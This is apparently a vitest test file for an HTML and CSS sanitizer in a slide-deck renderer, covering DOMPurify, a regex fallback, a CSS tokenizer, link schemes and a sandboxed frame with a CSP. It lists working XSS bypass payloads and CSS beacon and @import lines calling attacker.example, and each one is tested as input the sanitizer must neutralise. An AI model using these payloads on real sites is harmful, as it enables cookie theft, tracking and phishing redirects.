// The `html` escape block's sanitizer (gslides-parity SPEC-3 0.27, 8.4; report 04 F4): the eight
// bypass payloads of the report inert through DOMPurify over jsdom and through the regular
// expression fallback, the CSS tokenizer's cases (@import, url() outside the deck, position:
// fixed, !important on z-index, @font-face), the style attribute allowlist, the link scheme, the
// write time stamp, and the frame document with its CSP.
import { afterAll, afterEach, beforeAll, describe, expect, it, vi } from 'vitest';

import DOMPurify from 'dompurify';
import { JSDOM } from 'jsdom';

import type { Block, BlockOf } from '@turboslide/schema/blocks';
import { isAllowedLink } from '@turboslide/schema/text';

import type { BlockContext } from '../blocks/context.ts';
import {
  HTML_PLATE_CLASS,
  htmlPlate,
  renderHtmlEscape,
  sanitizeHtml,
  scopeCss,
} from '../blocks/html-escape.ts';
import { renderBlock } from '../blocks/render-block.ts';
import {
  sanitizeCss,
  sanitizeDeclaration,
  sanitizeStyleAttribute,
  urlsAllowed,
} from '../sanitize/css.ts';
import {
  buildFrameSource,
  frameCsp,
  frameDocument,
  frameThemeCss,
  htmlBlockPolicy,
  htmlFrameFor,
  noteDocument,
} from '../sanitize/frame.ts';
import {
  FORBIDDEN_TAGS,
  bindPurifier,
  createPurifier,
  loadPurifier,
  purifierNow,
  sanitizeHtmlBlock,
  sanitizeHtmlRegex,
  sanitizeMarkup,
} from '../sanitize/html.ts';

/** The eight payloads of report 04 F4, each with what must not survive. */
const PAYLOADS: { name: string; html: string; forbidden: RegExp[] }[] = [
  {
    name: '1 attribute separator: <img/src=x/onerror=...>',
    html: '<img/src=x/onerror=alert(document.cookie)>',
    forbidden: [/onerror/i],
  },
  {
    name: '2 entity encoded scheme',
    html: '<a href="jav&#x61;script:alert(1)">click</a><a href="&#106;avascript:alert(1)">two</a>',
    forbidden: [/href="jav/i, /href="&#106;/i, /javascript:/i],
  },
  {
    name: '3 form action and formaction',
    html: '<form action="javascript:alert(1)"><button>Continue</button></form><button formaction="javascript:alert(1)">x</button>',
    forbidden: [/<form/i, /formaction/i, /javascript:/i],
  },
  {
    name: '4 svg xlink:href with an entity encoded scheme',
    html: '<svg><a xlink:href="&#x6A;avascript:alert(1)"><text>x</text></a></svg>',
    forbidden: [/xlink:href="&#x6a;/i, /javascript:/i],
  },
  {
    name: '5 math maction',
    html: '<math><maction actiontype="statusline#http://x" xlink:href="javascript:alert(1)"><mi>x</mi></maction></math>',
    forbidden: [/<math/i, /<maction/i, /javascript:/i],
  },
  {
    name: '6 style element with @import and a fixed beacon',
    html: '<style>@import url("https://attacker.example/steal.css"); .x { position: fixed; background: url("https://attacker.example/b") }</style><div class="x">y</div>',
    forbidden: [/<style/i, /@import/i, /attacker\.example/i],
  },
  {
    name: '7 base href',
    html: '<base href="https://attacker.example/"><a href="https://ok.example/x">x</a>',
    forbidden: [/<base/i, /attacker\.example/i],
  },
  {
    name: '8 meta refresh',
    html: '<meta http-equiv="refresh" content="0;url=https://attacker.example/login"><p>hello</p>',
    forbidden: [/<meta/i, /attacker\.example/i],
  },
  {
    name: '9 svg animation elements that set href over time',
    html: '<svg><a><animate attributeName="href" values="javascript:alert(1)"/><set attributeName="href" to="javascript:alert(1)"></set><animateMotion dur="1s"></animateMotion><text>x</text></a></svg>',
    forbidden: [/<animate/i, /<set/i, /javascript:/i],
  },
];

function context(extra: Partial<BlockContext> = {}): BlockContext {
  return {
    slideId: 's1',
    theme: 'light',
    blockAttrs: true,
    gtWord: true,
    image: () => undefined,
    assetUrl: (path) => `/decks/x/${path}`,
    slotWidth: 1326,
    slide: { kind: 'content' },
    rasters: [],
    warnings: [],
    rasterCount: 0,
    ...extra,
  };
}

const block = (html: string, css = ''): BlockOf<'html'> =>
  ({ id: 'ex', type: 'html', css, html, note: 'A table.' }) as BlockOf<'html'>;

describe('the parser sanitizer (DOMPurify over jsdom)', () => {
  beforeAll(() => {
    bindPurifier(createPurifier(DOMPurify(new JSDOM('').window), 'jsdom'));
  });
  afterAll(() => bindPurifier(null));

  for (const payload of PAYLOADS) {
    it(`leaves payload ${payload.name} inert`, () => {
      const out = sanitizeMarkup(payload.html);
      expect(out.parsed).toBe(true);
      expect(out.changed).toBe(true);
      for (const pattern of payload.forbidden) expect(out.html, payload.name).not.toMatch(pattern);
      // and through the block renderer, the page never sees it either
      const rendered = renderHtmlEscape(block(payload.html), context());
      for (const pattern of payload.forbidden) expect(rendered, payload.name).not.toMatch(pattern);
    });
  }

  it('keeps ordinary markup, deck asset images and https links, and passes style through the allowlist', () => {
    const html =
      '<div class="lay"><h3>Fixed</h3><img src="assets/site-home-light.jpg" data-dark="assets/site-home-dark.jpg" alt="x"><a href="https://ok.example/x">ok</a><p style="color: red; position: fixed; background: url(https://evil.example/x)">p</p></div>';
    const out = sanitizeMarkup(html);
    expect(out.html).toContain('<h3>Fixed</h3>');
    expect(out.html).toContain('src="assets/site-home-light.jpg"');
    expect(out.html).toContain('data-dark="assets/site-home-dark.jpg"');
    expect(out.html).toContain('href="https://ok.example/x"');
    expect(out.html).toContain('style="color: red"');
    expect(out.html).not.toContain('fixed');
    expect(out.html).not.toContain('evil.example');
    const clean = sanitizeMarkup('<div><p>hello</p></div>');
    expect(clean.changed).toBe(false);
    // a style attribute that loses everything is dropped
    expect(sanitizeMarkup('<p style="position: fixed">x</p>').html).toBe('<p>x</p>');
    for (const tag of FORBIDDEN_TAGS)
      expect(sanitizeMarkup(`<${tag}>x</${tag}>`).html).not.toContain(`<${tag}`);
  });

  it('stamps a block at write time and reports what changed', async () => {
    const dirty = block(
      '<div onclick="alert(1)">x</div>',
      '@import url("https://a.example/x.css"); .a { color: red; position: sticky }',
    );
    const result = await sanitizeHtmlBlock(dirty);
    expect(result.block.htmlSanitized).toBe(true);
    expect(result.block.html).toBe('<div>x</div>');
    expect(result.block.css).toBe('.a { color: red; }');
    expect(result.changed).toBe(true);
    expect(result.droppedCss).toEqual([
      '@import url("https://a.example/x.css")',
      '.a { position: sticky }',
    ]);
    const again = await sanitizeHtmlBlock(result.block);
    expect(again.changed).toBe(false);
  });
});

describe('the regular expression fallback (no parser loaded)', () => {
  it('still removes the script bearing parts of every payload', () => {
    bindPurifier(null);
    expect(purifierNow()).toBeNull();
    for (const payload of PAYLOADS) {
      const out = sanitizeHtmlRegex(payload.html);
      for (const pattern of payload.forbidden) expect(out, payload.name).not.toMatch(pattern);
    }
    const out = sanitizeMarkup('<div onclick="x">a</div>');
    expect(out.parsed).toBe(false);
    expect(out.html).toBe('<div>a</div>');
    expect(sanitizeHtml('<p>keep</p>')).toBe('<p>keep</p>');
  });

  it('loads the parser lazily and binds it once', async () => {
    bindPurifier(null);
    const purifier = await loadPurifier();
    expect(purifier.host).toBe('jsdom');
    expect(purifierNow()).toBe(purifier);
    expect(await loadPurifier()).toBe(purifier);
    bindPurifier(null);
  });
});

describe('the parser under jsdom', () => {
  // patches/parse5@7.3.0.patch (GHSA-wp8c-jm64-5g84): unpatched, the pair decodes to 0x110000 and
  // the parse throws a RangeError
  it('parses two low surrogates in a row', () => {
    const { window } = new JSDOM('<p>\uDC00\uDC00 kept</p>');
    expect(window.document.querySelector('p')?.textContent).toContain(' kept');
  });
});

describe('in a page the inline path waits for the parser (HR-W#6, CRIT-M9)', () => {
  const parser = () => createPurifier(DOMPurify(new JSDOM('').window), 'jsdom');
  afterEach(() => {
    vi.unstubAllGlobals();
    bindPurifier(null);
  });

  it('sanitizeHtml answers the plate in a page with no parser, and the cleaned markup with one', () => {
    const html = '<div class="lay"><h3>Fixed</h3><p onclick="x">a</p></div>';
    const plate = sanitizeHtml(html, { purifier: null, page: true, note: 'Pricing table' });
    expect(plate).toBe(htmlPlate('Pricing table'));
    expect(plate).toContain(`class="${HTML_PLATE_CLASS}"`);
    expect(plate).toContain('<p>Pricing table</p>');
    expect(plate).not.toContain('class="lay"');
    expect(plate).not.toContain('Fixed');
    expect(sanitizeHtml(html, { purifier: null, page: true })).toContain(
      '<p>Loading the HTML block</p>',
    );
    const cleaned = sanitizeHtml(html, { purifier: parser(), page: true });
    expect(cleaned).toBe('<div class="lay"><h3>Fixed</h3><p>a</p></div>');
    // outside a page nothing changes: the regular expressions when no parser has loaded
    expect(sanitizeHtml(html, { purifier: null, page: false })).toBe(
      '<div class="lay"><h3>Fixed</h3><p>a</p></div>',
    );
  });

  it('escapes the note on the plate', () => {
    const plate = htmlPlate('<b>x</b> & "y"');
    expect(plate).toContain('&lt;b&gt;x&lt;/b&gt; &amp; &quot;y&quot;');
    expect(plate).not.toContain('<b>');
  });

  it('renders the plate without the block CSS in a page until the parser loads, then the block', () => {
    vi.stubGlobal('window', {});
    vi.stubGlobal('document', {});
    const html = block('<div class="lay"><h3>Fixed</h3></div>', '.lay { color: red }');
    const before = renderHtmlEscape(html, context());
    expect(before).toContain(HTML_PLATE_CLASS);
    expect(before).not.toContain('<h3>Fixed</h3>');
    expect(before).not.toContain('<style>');
    bindPurifier(parser());
    const after = renderHtmlEscape(html, context());
    expect(after).not.toContain(HTML_PLATE_CLASS);
    expect(after).toContain('<h3>Fixed</h3>');
    expect(after).toContain('<style>');
  });

  it('keeps the server render as it was: no plate outside a page', () => {
    const rendered = renderHtmlEscape(block('<div><h3>Fixed</h3></div>'), context());
    expect(rendered).not.toContain(HTML_PLATE_CLASS);
    expect(rendered).toContain('<h3>Fixed</h3>');
  });
});

describe('the CSS tokenizer', () => {
  it('drops @import, @font-face and @namespace, foreign url(), fixed and sticky, !important on z-index, and keeps the rest', () => {
    const out = sanitizeCss(`
      /* a comment */
      @import url("https://attacker.example/steal.css");
      @font-face { font-family: X; src: url(https://attacker.example/x.woff2); }
      @namespace svg url(http://www.w3.org/2000/svg);
      .ts-x-s-b { position: fixed; inset: 0; z-index: 2147483647 !important; background: url("https://attacker.example/beacon?deck=1") }
      .lay { display: flex; gap: 8px; background: url(assets/site-home-light.jpg) }
      .pic { background-image: url("data:image/png;base64,AAAA") }
      .bad { width: expression(alert(1)); behavior: url(x.htc); -moz-binding: url(y.xml) }
      @media (min-width: 600px) { .lay { flex-direction: column } .fixed { position: sticky } }
    `);
    expect(out.css).not.toMatch(
      /@import|@font-face|@namespace|attacker\.example|fixed|sticky|expression|behavior|-moz-binding/,
    );
    expect(out.css).toContain('.ts-x-s-b { inset: 0; z-index: 2147483647; }');
    expect(out.css).toContain(
      '.lay { display: flex; gap: 8px; background: url(assets/site-home-light.jpg); }',
    );
    expect(out.css).toContain('.pic { background-image: url("data:image/png;base64,AAAA"); }');
    expect(out.css).toContain('@media (min-width: 600px) { .lay { flex-direction: column; } }');
    expect(out.css).not.toContain('.bad');
    expect(out.dropped.length).toBeGreaterThanOrEqual(8);
    expect(sanitizeDeclaration('color: red')).toBe('color: red');
    expect(sanitizeDeclaration('position: absolute')).toBe('position: absolute');
    expect(sanitizeDeclaration('position:fixed')).toBeNull();
    expect(urlsAllowed('url(assets/a.png), url("data:image/gif;base64,R0")')).toBe(true);
    expect(urlsAllowed('url(https://x.example/a.png)')).toBe(false);
    expect(urlsAllowed('url(/etc/passwd)')).toBe(false);
    expect(sanitizeStyleAttribute('color: red; position: fixed; top: 0')).toBe(
      'color: red; top: 0',
    );
    // a clean stylesheet is unchanged in substance, so the GT deck's escape blocks keep their pixels
    const clean = sanitizeCss('.lay { display: flex }\n.lay h3 { margin: 0 }');
    expect(clean.dropped).toEqual([]);
    expect(scopeCss(clean.css, '.ts-x-s-ex')).toContain(
      '.ts-sheet .ts-x-s-ex .lay { display: flex; }',
    );
  });
});

describe('the link scheme (SPEC-3 8.4 item 3, the schema)', () => {
  it('accepts https, http, mailto, tel and the slide forms, refuses javascript, data and entities', () => {
    for (const ok of [
      'https://a.example',
      'http://a.example',
      'mailto:a@example.test',
      'tel:+1',
      '#s/intro',
      '#next',
    ])
      expect(isAllowedLink(ok), ok).toBe(true);
    for (const bad of [
      'javascript:alert(1)',
      'data:text/html,x',
      'jav&#x61;script:alert(1)',
      'vbscript:x',
      'x/y',
      '',
    ])
      expect(isAllowedLink(bad), bad).toBe(false);
  });
});

describe('the frame document (SPEC-3 8.4 item 2)', () => {
  it('carries the default-src none policy, the theme variables, the scoped CSS and the resolved images', () => {
    bindPurifier(createPurifier(DOMPurify(new JSDOM('').window), 'jsdom'));
    try {
      const sheet =
        ".ts-sheet {\n  --paper: #ffffff;\n  --ink: #070707;\n}\n.ts-sheet[data-theme='dark'] {\n  --paper: #070707;\n  --ink: #ffffff;\n}\n.ts-sheet * {\n  box-sizing: border-box;\n}\n.ts-sheet .frame { border: 0 }";
      expect(frameThemeCss(sheet, 'light')).toBe(
        ':root {\n  --paper: #ffffff;\n  --ink: #070707;\n}\n* {\n  box-sizing: border-box;\n}',
      );
      expect(frameThemeCss(sheet, 'dark')).toContain('--ink: #ffffff');
      expect(frameCsp()).toBe(
        "default-src 'none'; img-src 'self' data:; style-src 'unsafe-inline'; font-src 'self' data:",
      );
      expect(frameCsp('abc.public.blob.vercel-storage.com')).toContain(
        "img-src 'self' data: https://abc.public.blob.vercel-storage.com",
      );
      const source = buildFrameSource(
        block(
          '<div class="lay"><img src="assets/site-home-light.jpg" data-dark="assets/site-home-dark.jpg" alt="x"><script>alert(1)</script></div>',
          '.lay { display: flex } @import url(https://x.example/a.css);',
        ),
        {
          theme: 'dark',
          assetUrl: (path) => `/decks/x/${path}`,
          sheetCss: sheet,
          slideId: 's1',
          slotHeight: 300,
        },
      );
      expect(source.height).toBe(300);
      expect(source.title).toBe('A table.');
      expect(source.srcdoc).toContain(
        "<meta http-equiv=\"Content-Security-Policy\" content=\"default-src 'none'; img-src 'self' data:; style-src 'unsafe-inline'; font-src 'self' data:\">",
      );
      expect(source.srcdoc).toContain('--ink: #ffffff');
      expect(source.srcdoc).toContain('.ts-sheet .ts-x-s1-ex .lay { display: flex; }');
      expect(source.srcdoc).toContain('src="/decks/x/assets/site-home-dark.jpg"');
      expect(source.srcdoc).not.toContain('<script');
      expect(source.srcdoc).not.toContain('@import');
      // the renderer emits the frame element with sandbox="" when the callback is set
      const rendered = renderBlock(
        block('<div>x</div>') as Block,
        context({ htmlFrame: htmlFrameFor({ theme: 'light', assetUrl: (path) => path }) }),
      );
      expect(rendered).toContain('<iframe class="ts-x-frame" sandbox=""');
      expect(rendered).toContain('srcdoc="');
      expect(rendered).not.toContain('<div>x</div>');
    } finally {
      bindPurifier(null);
    }
  });

  it('renders the note in a plate when the policy refuses the frame', () => {
    expect(htmlBlockPolicy({ sharedBeyondOwner: false, allowHtmlBlocks: false })).toBe('frame');
    expect(htmlBlockPolicy({ sharedBeyondOwner: true, allowHtmlBlocks: false })).toBe('note');
    expect(htmlBlockPolicy({ sharedBeyondOwner: true, allowHtmlBlocks: true })).toBe('frame');
    expect(
      htmlBlockPolicy({ sharedBeyondOwner: false, allowHtmlBlocks: true, flagOn: false }),
    ).toBe('note');
    const note = noteDocument(block('<b>x</b>'), 'light');
    expect(note).toContain('A table.');
    expect(note).not.toContain('<b>');
    const source = buildFrameSource(block('<b>x</b>'), {
      theme: 'light',
      assetUrl: (p) => p,
      policy: 'note',
    });
    expect(source.srcdoc).toContain('ts-x-note');
    expect(source.srcdoc).not.toContain('<b>x</b>');
    expect(
      frameDocument({ html: '<p>x</p>', css: '', scope: 'ts-x-a-b', theme: 'light' }),
    ).toContain(
      '<div class="ts-sheet" data-theme="light"><div class="ts-x-a-b"><p>x</p></div></div>',
    );
  });
});
